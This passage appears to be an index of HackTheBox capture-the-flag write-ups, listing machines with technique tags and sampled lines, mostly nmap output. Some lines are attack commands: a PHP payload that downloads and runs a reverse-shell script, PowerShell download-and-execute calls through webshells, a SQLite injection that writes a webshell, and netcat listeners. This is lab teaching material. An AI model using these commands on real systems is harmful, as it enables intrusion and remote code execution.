  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-09 12:55 EST`
  - `was a part of the 2021 HackTheBox Uni CTF. I played with an RCE vulnerability in Jenkins (CVE-2019-1003000) on Jeeves in`
  - `python CVE-2024-23897/poc.py http://<IP>:8080/ /etc/passwd`
  - `<idToDirectoryNameMap class="concurrent-hash-map">: No such item ‘ <idToDirectoryNameMap class="concurrent-hash-map">’ exists.`
  - `<domainCredentialsMap class="hudson.util.CopyOnWriteMap$Hash"/>: No such item ‘ <domainCredentialsMap class="hudson.util.CopyOnWriteMap$Hash"/>’ exists.`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `Under “Plugins” in “Manage Jenkins”, there’s are a few. One of interest is the SSH Agent Plugin and SSH Build Agents Plugin:`

## Busqueda
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/08/12/htb-busqueda.html
- Techniques indexées : flask, ubuntu, searchor, feroxbuster, python-eval, command-injection, burp, burp-repeater
  - `I’ll try submitting that payload by finding the POST request in Burp Proxy, and sending that request to Burp Repeater. There, I’ll edit the`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-09 17:17 EDT`
  - `class. Because enum in Python is a set of members, each being a key-value pair, the syntax for getting members is the same as passing a dictionary.`
  - `docker-ps : List running docker containers`
  - `docker-inspect : Inpect a certain docker container`
  - `python3 /opt/scripts/system-checkup.py docker-ps`
  - `python3 /opt/scripts/system-checkup.py docker-inspect`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Cache
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/10/10/htb-cache.html
- Techniques indexées : ubuntu, gobuster, vhosts, javascript, credentials, password-reuse, wfuzz, openemr
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-10 14:20 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-10 14:21 EDT`
  - `Now that I have the version, I’m particularly interesting in that RCE exploit against “< 5.0.1”.`
  - `With the authentication bypass I gain access to many of the pages that the report shows with SQL injection vulnerabilities. For example, the POC for`
  - `will nail it. I’ll go into Burp, find that request, and “copy to file”. I’ll edit the url to remove the injection part, leaving this:`
  - `cookie is the one that was validated with the auth bypass. Then I can run`
  - `sqlmap identified the following injection point(s) with a total of 45 HTTP(s) requests:`
  - `python ./openemr-rce.py`

## Calamity
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/08/27/htb-calamity.html
- Techniques indexées : gobuster, webshell, scripting, filter, phpbash, steganography, audacity, lxd
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-24 06:44 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-24 06:47 EDT`
  - `'html=<?php system("wget <IP>/rev.py -O /dev/shm/r.py; python /dev/shm/r.py"); ?>'`
  - `//this shall trigger a buffer overflow`
  - `function as above to read up to 100 bytes from that file into the 64 byte buffer, which is an obvious overflow (and is called out by the comments).`
  - `But when I ran the exploit, it just crashed. I went with the manual method I used above to step through in gdb. When it crashed, the context was:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`

## Canape
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/09/15/htb-canape.html
- Techniques indexées : python, python-pickle, deserialization, couchdb, flask, pip, sudo, cve-2017-12635
  - `To get a payload that works, start with a python script that uses pickle to serialize a class to a file. Then open the python shell and`
  - `Also, make sure you’re using the same version of Python as the server, as pickle is not the same between legacy python and python3.`
  - `There’s a webserver with .git on 80, and ssh running on 65535, and it looks like we’re dealing with Ubuntu:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-04-17 14:36 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-04-17 14:37 EDT`
  - `But before playing with the site too much, I’ll check out the .git path identified in the nmap scripts:`
  - `.git <IP>/.git`
  - `nmap/alltcp <IP>`

## Cap
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/10/02/htb-cap.html
- Techniques indexées : pcap, idor, feroxbuster, wireshark, credentials, capabilities, linpeas
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-22 06:50 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-22 06:51 EDT`
  - `lrwxrwxrwx 1 root root 9 Mar 13 2020 /usr/bin/python3 -> python3.8`
  - `found three open TCP ports, FTP (21), SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 12.00 seconds`

## Caption
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/01/25/htb-caption.html
- Techniques indexées : python, flask, varnish, cache, feroxbuster, gitbucket, thrift, golang
  - `E--<a href="#ssh">SSH</a>-->F[<a href="#ssh">Shell as\nmargo</a>];`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-16 17:12 EDT`
  - `header shows Werkzeug and Python, suggesting this is a Python Flask application. The 404 page shows the`
  - `Python 3.12.3 (main, Sep 11 2024, 14:17:37) [GCC 13.2.0] on linux`
  - `Putting that all together, I’ll wait for the cache to clear and poison it again, this time with an XSS payload. I already showed that the cookie is not`
  - `To get command injection, I need to get the injection into either the`
  - `D--<a href="#cve-2023-37474">Directory\nTraversal</a>-->E(<a href="#cve-2023-37474">System\nFile Read</a>)`
  - `finds three open TCP ports, SSH (22) and two HTTP (80, 8080):`

## CarpeDiem
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/12/03/htb-carpediem.html
- Techniques indexées : feroxbuster, wfuzz, vhosts, php, trudesk, html-file, upload, burp
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-28 13:59 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-28 14:49 UTC`
  - `I’ll send the upload request to Burp Repeater and start to build it out. Form data is defined in`
  - `Upload Webshell`
  - `and upload it to the container using a Python webserver and`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2022-11-28 20:48 UTC`
  - `to get a proxy into this network (though it’s possible to complete CarpeDiem without this). I’ll host it with Python, and the upload it with`
  - `proxychains curl <IP>:27017`

## Carrier
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/16/htb-carrier.html
- Techniques indexées : injection, command-injection, bgp-hijack, gobuster, snmp, snmpwalk, pivot, container
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-21 15:58 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-21 15:59 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-21 16:27 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-11 14:05 EDT`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2019-03-11 19:01 UTC`
  - `It happens that the password for FTP is also the root password for the host, and ssh root logins are allowed. So, from my Kali host, I can ssh into <IP> as root:`
  - `In the traffic above, I’ll see <IP> connect to ssh on <IP> (this router). Something in the webpage is causing the ssh to happen.`
  - `"ssh -i /var/www/.ssh/id_rsa root@<IP> 'ps waux | grep "`

## Cascade
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/07/25/htb-cascade.html
- Techniques indexées : rpc, ldap, ldapsearch, smb, tightvnc, vncpwd, evil-winrm, crackmapexec
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-29 06:19 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-29 06:20 EDT`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.46 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `53/tcp open domain Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)`
  - `Service Info: Host: CASC-DC1; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows`

## Cat
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/05/htb-cat.html
- Techniques indexées : ubuntu, feroxbuster, php, source-code, git, git-dumper, xss, html-injection
  - `I’ll show two ways to bypass this filter and steal the admin cookie. The first is via a standard XSS payload in the username field. The second is using an HTML injection with`
  - `git-dumper http://cat.htb/.git git`
  - `git:x:114:119:Git Version Control,,,:/home/git:/bin/bash`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-03 14:39 EST`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-03 15:54 EST`
  - `extension, and then write a webshell into it. When I load this SQLite DB, the webshell will be executed as PHP code.`
  - `muffins'); ATTACH DATABASE '/var/www/0xdf.php' as db; CREATE TABLE db.pwn (stuff text); INSERT INTO db.pwn (stuff) VALUES ("test");-- -`
  - `<meta name="description" content="Gitea (Git with a cup of tea) is a painless self-hosted Git service written in Go">`

## Catch
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/07/23/htb-catch.html
- Techniques indexées : apk, android, feroxbuster, gitea, swagger, lets-chat, cachet, jadx
  - `. [CVE-2021-39172, CVE-2021-39173, and CVE-2021-39174]`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-11 20:41 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-11 20:43 UTC`
  - `SSTI vulnerability, shown by the author of CVE-2021-39165. [No CVE]`
  - `git clone https://github.com/MobSF/Mobile-Security-Framework-MobSF.git`
  - `The user 61b86f15fe190b466d476bf5 makes some credentials for john! They don’t work over SSH:`
  - `ssh john@<IP>`
  - `to access Cachet as john. But this time, I’ll use the info leak CVE to get the environment variables directly, skipping the need for RCE in the container:`

## Celestial
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/08/25/htb-celestial.html
- Techniques indexées : nodejs, deserialization, pspy, cron, oswe-like
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-04-01 20:19 EDT`
  - `There’s a cookie set, and it looks base64 encoded.`
  - `The cookie set on the page is base64. Let’s decode:`
  - `Finally, we’ll base64 encode that to get to the format of the cookie. I’ll use`
  - `Use burp to intercept a web request and add our modified cookie. One submitting, the page returns:`
  - `An nmap scan of the box shows port 3000 running http open:`
  - `nmap/initial <IP>`
  - `Nmap scan report for <IP>`

## Cerberus
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/07/29/htb-cerberus.html
- Techniques indexées : ttl, wireshark, dig, ffuf, icinga, github, cve-2022-24716, cve-2022-24715
  - `is CVE-2022-24715, which they label as RCE, but it’s really an arbitrary file write vulnerability that can be used to get RCE. The issues is in the`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-21 19:54 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-21 19:58 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-07-28 09:56 EDT`
  - `. The final response sets a cookie that looks like a standard PHP session cookie:`
  - `- read each commit hash from the previous command, looping over them with the hash stored in the`
  - `that includes a Python POC. This vulnerability is tracked as CVE-2022-31214.`
  - `Reviewing the exploit, it needs two terminals to work. I’ll get a second one using the same foothold (and get a full PTY using the script technique), and run the exploit:`

## Cereal
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/05/29/htb-cereal.html
- Techniques indexées : iis, windows, vhosts, wfuzz, feroxbuster, react, dotnet, csharp
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-11 16:20 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-11 16:21 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-11 16:48 EST`
  - `// authentication successful so generate jwt token`
  - `// store user details and jwt token in local storage to keep user logged in between page refreshes`
  - `// return authorization header with jwt token`
  - `Putting all of that together, I’ll create a JWT using Python:`
  - `to fetch the malicious object. I’ll need to add the JWT token in as a header as well.`

## Certificate
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/10/04/htb-certificate.html
- Techniques indexées : windows, active-directory, netexec-hosts, upload, feroxbuster, webshell, php, null-byte
  - `I’ll start the BloodHound-CE docker, and upload the data.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-05 18:42 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-05 18:44 UTC`
  - `. If I just used a straight PHP webshell, it did upload, but it gets eaten by Defender on first access.`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `hashcat lion.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`

## Certified
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/03/15/htb-certified.html
- Techniques indexées : assume-breach, netexec, bloodhound, bloodhound-ce, bloodhound-python, writeowner, adcs, oweredit-py
  - `git clone https://github.com/dirkjanm/BloodHound.py.git`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-27 06:37 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-27 06:39 EDT`
  - `git checkout bloodhound-ce`
  - `installed package bloodhound 1.7.2, installed using Python 3.12.3`
  - `- bloodhound-python`
  - `of Bloodhound runs from a Docker container, which is very nice for avoiding installing Neo4j and other dependencies. To start it, I’ll use this command from the`
  - `Nmap scan report for <IP>`

## Chainsaw
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/11/23/htb-chainsaw.html
- Techniques indexées : ftp, solidity, smart-contract, blockchain, python, web3, remix, command-injection
  - `/opt/john/run/john bobby.key.enc.john`
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-07-04 15:15 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-07-04 15:16 EDT`
  - `system("sudo -i -u root /root/ChainsawCl"...[sudo] password for bobby:`
  - `shows three ports open. FTP (TCP 21) and SSH (TCP 22) are common. TCP 9810 is unknown to me:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Chaos
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/05/25/htb-chaos.html
- Techniques indexées : webmin, gobuster, wordpress, wpscan, imap, openssl, roundcube, wfuzz
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-15 19:41 EST`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.24 seconds`
  - `nmap/scripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 43.20 seconds`
  - `Gobuster v2.0.1 OJ Reeves (@TheColonial)`

## Charon
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/02/16/htb-charon.html
- Techniques indexées : gobuster, sqli, injection, command-injection, filter, bash, waf, crackstation
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-09 17:15 EST`
  - `Upload Webshell`
  - `, turn on Burp intercept, and upload it. The request looks like:`
  - `. I have another short webshell that starts off with the header of a PNG file, but then is a webshell:`
  - `sudo nc -lnvp 443`
  - `). Still, I can upload it. I’ll start a Python HTTP server in`
  - `wget <IP>/nc.traditional`
  - `The bypass was so easy because it was literally just looking for these strings. Next, it makes sure that the user has both a`

## Chatterbox
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/06/18/htb-chatterbox.html
- Techniques indexées : msfvenom, meterpreter, achat, autorunscript, nishang, oscp-like-v2, oscp-like-v1
  - `# Nmap 7.60 scan initiated Tue Mar 6 20:35:14 2018 as: nmap -sV -sC -oA nmap/initial <IP>`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-09 22:51 EST`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-09 22:50 EST`
  - `SEH-based stack buffer overflow`
  - `that likely that UDP 9256 is also listening, just not in a way that nmap responds to. To check, I scanned my Windows VM with nmap and got the same results:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-12 19:26 EDT`
  - `Exploit-DB Python Script`
  - `on exploit-db for this exploit. In it’s default state, it will launch calc. We’ll update the server address to the IP of the Windows VM, and give it a run:`

## Checker
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/05/31/htb-checker.html
- Techniques indexées : ubuntu, bookstack, laravel, teampass, cve-2023-1545, sqli, hashcat, 2fa
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-02-22 15:48 EST`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `I’ll send this request to repeater. For the payload, I want a base64-encoded URL:`
  - `I’ll take the result (minus any trailing “=”) and wrap it in the payload shown in the POC exploit:`
  - `I have a user, reader, and their password that works for SSH, but 2FA is enabled. Searching for things like “Linux SSH 2fa” returns`
  - `The program writes a string to a shared memory buffer, sleeps for one second, and then uses that buffer to craft a command sent to`
  - `does, and generate the same random number, and write a command injection payload into the file.`

## Chemistry
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/03/08/htb-chemistry.html
- Techniques indexées : cif, flask, feroxbuster, cve-2024-23346, pymatgen, deserialization, crackstation, python-aiohttp
  - `I’ll send one of these requests to Burp Repeater and update the path with the directory traversal payload:`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-09 14:00 EDT`
  - `To exploit Chemistry it’s not critical to completely understand how this exploit works, but it’s always good to take a look. The vulnerability is in the`
  - `finds two open TCP ports, SSH (22) and HTTP (5000):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.86 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)`

## Cicada
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/02/15/htb-cicada.html
- Techniques indexées : netexec, rid-cycle, password-spray, backup-operators, sebackupprivilege, reg-py, secretsdump, ntds
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-26 14:56 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-26 14:58 EDT`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.40 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 97.98 seconds`
  - `netexec smb CICADA-DC`
  - `<IP> 445 CICADA-DC 1104: CICADA\john.smoulder (SidTypeUser)`

## Clicker
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/01/27/htb-clicker.html
- Techniques indexées : ubuntu, ffuf, php, feroxbuster, nfs, source-code, mass-assignment, newline-injection
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-25 00:19 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-25 00:26 EST`
  - `Bypass Check via Newline Injection`
  - `Bypass Check via SQL Injection`
  - `I’ll grab a basic XXE payload (for example from`
  - `finds nine open TCP ports, SSH (22), HTTP (80), and seven related to NFS:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Code
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/02/htb-code.html
- Techniques indexées : ubuntu, python, flask, feroxbuster, filter, ffuf, youtube, crackstation
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-25 21:22 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-25 21:23 UTC`
  - `If I send that request to Burp Repeater and some playing around shows that the word “import” is blocked. For example, missing the final “t” returns a Python error:`
  - `I won’t really end up using this, but it’s still an interesting exercise. I’ll create a list of Python keywords using a Python script:`
  - `An individual user will have basically the same attributes as shown above. I’ll get the username and <REDACTED> here I can crack the hash and SSH in as martin as`
  - `finds two open TCP ports, SSH (22) and HTTP (5000):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Coder
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/12/16/htb-coder.html
- Techniques indexées : windows, smb, netexec, smbclient, adcs, teamcity, reverse-engineering, dotnet
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-17 15:33 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-17 15:58 EST`
  - `Initialized empty Git repository in /home/oxdf/repo/.git/`
  - `I’ll collect Bloodhound data using the Python script remotely from my host:`
  - `bloodhound-python`
  - `I’ll upload that data into the Bloodhound GUI. The first thing I typically do is mark the users I own as owned. In this case, that’s svc_teamcity, e.black, and probably s.blade.`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.70 seconds`

## CodeTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/01/31/htb-codetwo.html
- Techniques indexées : linux, ubuntu, python, flask, gunicorn, javascript, sandbox-escape, cve-2024-28397
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-17 18:22 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-17 18:23 UTC`
  - `The payload works to get back to the Python`
  - `in my terminal, it’s a list of two byte strings. Those may not serialize well. The first item is STDOUT:`
  - `sudo nc -lnvp 443`
  - `finds two open TCP ports, SSH (22) and HTTP (8000):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`

## Codify
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/04/06/htb-codify.html
- Techniques indexées : ubuntu, nodejs, express, js-vm2, cve-2023-37903, cve-2023-37466, cve-2023-32314, cve-2023-30547
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-04 00:06 EDT`
  - `hashcat joshua.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Putting that together, I can write a Python script that will try all characters to find the <REDACTED> python3`
  - `finds three open TCP ports, SSH (22) and two HTTP (80 and 3000):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.84 seconds`

## Compiled
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/12/14/htb-compiled.html
- Techniques indexées : cpp, csharp, git, gitea, flask, python, cve-2024-32002, git-hooks
  - `<IP> - - [29/Jul/2024 16:35:06] "GET /testgit.git/info/refs?service=git-upload-pack HTTP/1.1" 404 -`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-29 15:53 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-29 15:55 EDT`
  - `git clone http://<IP>:3000/0xdf/hook.git`
  - `git clone http://<IP>:3000/0xdf/captain.git`
  - `git hash-object`
  - `dot-git.hash`
  - `This is the least intuitive part of the exploit to me. It’s not a Linux symlink, but a Git symlink. The main point here is to write the`

## Compromised
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/01/23/htb-compromised.html
- Techniques indexées : ubuntu, litecart, searchsploit, gobuster, mysql, credentials, php, mysql-udf
  - `extension, but I can catch the request in Burp (or use the exploit script to bypass client-side filtering) and change the file name to`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-16 07:19 EST`
  - `The exploit is a pretty simple upload vulnerability, where a PHP file can be uploaded using the vQmods interface in LiteCart. I’ll log into the admin interface at`
  - `I’ll use the exploit script from here out, but it would be just as easy to do things manually. Running the exploit from`
  - `The exploit is nice enough to give me the address of the webshell, and visiting it returns an empty page:`
  - `So the upload succeeded, but the execution isn’t working. I can check that a different way by modifying the script. It’s this line that sets the payload:`
  - `I modified the exploit again to upload a PHP file that allows me to get files and directories:`
  - `got first blood by using the webshell to find the PAM backdoor, and then executing it from the webshell like this:`

## Conceal
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/05/18/htb-conceal.html
- Techniques indexées : snmp, snmpwalk, ike, ipsec, ike-scan, strongswan, iis, gobuster
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-13 16:34 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-13 16:37 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-14 01:54 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-14 01:46 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-14 08:33 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-14 08:36 EST`
  - `curl http://<IP>/upload/0xdf.asp?cmd`
  - `46 curl "http://<IP>/upload/0xdf.asp?cmd=powershell%20iex(New-Object%20Net.Webclient).downloadstring(%27http://`

## Control
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/04/25/htb-control.html
- Techniques indexées : mysql, http-header, wfuzz, sqli, injection, mysql-file-write, hashcat, powershell-run-as
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-23 14:01 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-23 14:03 EST`
  - `Since my current user has FILE priv, I’m going to write a webshell on the box. I’ll issue the following POST which should print out a webshell:`
  - `'<IP>/_0xdf.php?cmd=powershell+wget+http://<IP>/nc`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 16.60 seconds`
  - `scans/nmap-tcpscripts <IP>`

## Conversor
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/03/21/htb-conversor.html
- Techniques indexées : burp, burp-repeater, ubuntu, flask, python, source-code, arbitrary-write, directory-traversal
  - `A-->E(<a href='#cve-2024-48990-w-python'>CVE-2024-48990\nwith Python</a>)`
  - `<!-- Nmap 7.94SVN scan initiated Sat Mar 7 21:52:53 2026 as: nmap -p 22,80 -sCV -oX nmap.xml conversor.htb -->`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-07 21:38 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-07 21:39 UTC`
  - `<?xml-stylesheet href="file:///usr/bin/../share/nmap/nmap.xsl" type="text/xsl"?>`
  - `"nmap -p 22,80 -sCV -oX nmap.xml conversor.htb"`
  - `I’ll send the upload request to Burp Repeater and change both the files:`
  - `CVE-2024-10224 / CVE-2024-11003`

## Corporate
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/07/13/htb-corporate.html
- Techniques indexées : ffuf, subdomain, sso, csp, content-security-policy, csp-evaluator, feroxbuster, html-injection
  - `git:x:113:119:Git Version Control,,,:/home/git:/bin/bash`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-08 14:18 EDT`
  - `talks about ways to exploit HTML injection. The first suggestion is using a`
  - `The cookie looks like a JWT, which is worth decoding:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-09 20:47 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-09 20:53 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-09 20:58 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-07-09 20:59 EDT`

## CozyHosting
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/03/02/htb-cozyhosting.html
- Techniques indexées : ubuntu, java, spring-boot, spring-boot-actuator, feroxbuster, command-injection, bash-ifs, bash-brace-expansion
  - `from Postgres, which is also the user’s password on the box. From there, I’ll abuse sudo ssh with the ProxyCommand option to get root.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-26 18:51 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-26 18:52 EST`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `. I actually use this in real life to connect to SSH servers through a socks proxy. I have an SSH config file that looks like this:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## Craft
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/01/04/htb-craft.html
- Techniques indexées : gogs, api, wfuzz, flask, python, python-eval, git, ssh
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-07-13 15:07 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-07-13 15:09 EDT`
  - `file. Looking at two SSH ports, this suggests I might find containers on this host. The port 22 SSH looks like`
  - `"Invalid token or no token found."`
  - `It also includes a token. That specific token ends up being useless, but I went down several rabbit holes trying to use this, which I’ll talk about in Beyond Root.`
  - `To get around this, I just had bash get me a token every time I wanted to run a command. I can get and save a token like this:`
  - `ssh/ ssh ssh_3bbd5276 n/a`
  - `reveals three open ports, HTTPS (TCP 443) and two SSH (22 and 6022):`

## Crafty
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/06/15/htb-crafty.html
- Techniques indexées : windows, minecraft, feroxbuster, wireshark, log4shell, log4j, minecraft-client, cve-2021-44228
  - `Running the updated exploit, I’ll send the payload to Minecraft. This time there’s only on hit at the exploit:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-10 15:30 EDT`
  - `git clone https://github.com/kozmer/log4j-shell-poc.git`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.58 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 9.95 seconds`
  - `curl http://crafty.htb:25565`

## CrimeStoppers
